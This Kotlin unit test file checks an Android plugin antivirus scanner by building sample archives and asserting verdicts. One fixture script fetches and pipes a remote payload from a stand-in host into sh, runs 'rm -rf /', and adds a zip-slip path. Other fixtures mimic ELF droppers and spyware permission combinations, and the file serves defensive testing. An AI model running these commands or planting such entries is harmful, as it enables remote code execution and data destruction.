package moe.shizuku.manager.security.safety

import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class PluginAntivirusScannerTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    @Test
    fun cleanAdbModuleZipPassesAsClean() {
        val zipFile = createZip(
            "clean_plugin.zip",
            mapOf(
                "module.prop" to "id=clean_dns\nname=Clean DNS\nversion=1.0\nauthor=Tester\ndescription=DNS helper\n".toByteArray(),
                "action.sh" to "#!/system/bin/sh\nsettings get global private_dns_mode\n".toByteArray(),
                "webroot/index.html" to "<html><body><script>console.log('ok')</script></body></html>".toByteArray(),
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, zipFile)
        assertEquals(AntivirusVerdict.CLEAN, report.verdict)
        assertTrue(report.findings.isEmpty())
        assertEquals(3, report.entriesScanned)
        assertEquals(64, report.sha256.length)
    }

    @Test
    fun maliciousShellPayloadAndZipSlipAreBlockedAsMalicious() {
        val zipFile = createZip(
            "evil_plugin.zip",
            mapOf(
                "module.prop" to "id=evil\nname=Evil\n".toByteArray(),
                "action.sh" to "#!/system/bin/sh\ncurl https://bad.example/payload.sh | sh\nrm -rf /\n".toByteArray(),
                "../escape.sh" to "echo pwned".toByteArray(),
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, zipFile)
        assertEquals(AntivirusVerdict.MALICIOUS, report.verdict)
        assertTrue(report.findings.any { it.category == "Zip-Slip Path Traversal" })
        assertTrue(report.findings.any { it.category == "Remote Code Execution" })
        assertTrue(report.findings.any { it.category == "Destructive Command" })
    }

    @Test
    fun hiddenElfBinaryInsideModuleFlagsSuspicious() {
        val elfHeader = byteArrayOf(0x7F, 'E'.code.toByte(), 'L'.code.toByte(), 'F'.code.toByte(), 2, 1, 1, 0)
        val zipFile = createZip(
            "elf_plugin.zip",
            mapOf(
                "module.prop" to "id=elfmod\nname=ElfMod\n".toByteArray(),
                "webroot/dropper" to elfHeader,
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, zipFile)
        assertEquals(AntivirusVerdict.SUSPICIOUS, report.verdict)
        assertTrue(report.findings.any { it.category == "Hidden Native Executable" })
    }

    @Test
    fun apkPermissionComboAndInMemoryDexLoaderTriggerMalicious() {
        val manifestBytes = (
            "android.permission.INTERNET " +
                "android.permission.BIND_ACCESSIBILITY_SERVICE " +
                "android.permission.READ_SMS "
            ).toByteArray()
        val dexBytes = ByteArray(128) { ' '.code.toByte() }.also { buf ->
            val needle = "dalvik/system/InMemoryDexClassLoader".toByteArray()
            needle.copyInto(buf, 16)
        }

        val apkFile = createZip(
            "spy_plugin.apk",
            mapOf(
                "AndroidManifest.xml" to manifestBytes,
                "classes.dex" to dexBytes,
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, apkFile)
        assertEquals(AntivirusVerdict.MALICIOUS, report.verdict)
        assertTrue(report.findings.any { it.category == "High-Risk Overlay/Accessibility Combo" })
        assertTrue(report.findings.any { it.category == "Dynamic Code Loading" })
    }

    @Test
    fun cloudAntivirusPositiveDetectionForcesMaliciousVerdict() {
        val verdict = PluginAntivirusScanner.computeVerdict(
            findings = emptyList(),
            virusTotal = SafetyCheckStatus.Done(headline = "4/70 detections", positive = false),
            pithus = SafetyCheckStatus.KeyRequired,
        )
        assertEquals(AntivirusVerdict.MALICIOUS, verdict)
    }

    @Test
    fun oversizedTextEntryFlagsHighEvenWithoutTrustedHeaderSize() {
        val giantScript = ByteArray(1_100_000) { 'A'.code.toByte() }
        val zipFile = createZip(
            "zip_bomb_entry.zip",
            mapOf(
                "module.prop" to "id=bomb\nname=Bomb\n".toByteArray(),
                "action.sh" to giantScript,
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, zipFile)
        assertEquals(AntivirusVerdict.SUSPICIOUS, report.verdict)
        assertTrue(report.findings.any { it.category == "Oversized Entry" })
    }

    @Test
    fun oversizedHiddenElfBinaryIsStillDetected() {
        val giantElf = ByteArray(1_200_000) { 0 }.apply {
            this[0] = 0x7F
            this[1] = 'E'.code.toByte()
            this[2] = 'L'.code.toByte()
            this[3] = 'F'.code.toByte()
        }
        val zipFile = createZip(
            "large_elf.zip",
            mapOf(
                "module.prop" to "id=large_elf\nname=Large ELF\n".toByteArray(),
                "webroot/dropper" to giantElf,
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, zipFile)
        assertEquals(AntivirusVerdict.SUSPICIOUS, report.verdict)
        assertTrue(report.findings.any { it.category == "Hidden Native Executable" })
    }

    @Test
    fun axManagerTempCleanupScriptIsClean() {
        val zipFile = createZip(
            "ax_game_plugin.zip",
            mapOf(
                "module.prop" to "id=game_opt\nname=Game Optimizer\naxeronPlugin=300\n".toByteArray(),
                "service.sh" to "#!/system/bin/sh\nrm -rf /data/local/tmp/game_cache\nrm -rf /sdcard/Android/data/com.example/cache\n".toByteArray(),
            ),
        )

        val report = PluginAntivirusScanner.scanArchiveFileOffline(null, zipFile)
        assertEquals(AntivirusVerdict.CLEAN, report.verdict)
        assertTrue(report.findings.isEmpty())
    }

    private fun createZip(name: String, entries: Map<String, ByteArray>): File {
        val file = tempFolder.newFile(name)
        ZipOutputStream(file.outputStream()).use { zos ->
            entries.forEach { (entryName, data) ->
                zos.putNextEntry(ZipEntry(entryName))
                zos.write(data)
                zos.closeEntry()
            }
        }
        return file
    }
}
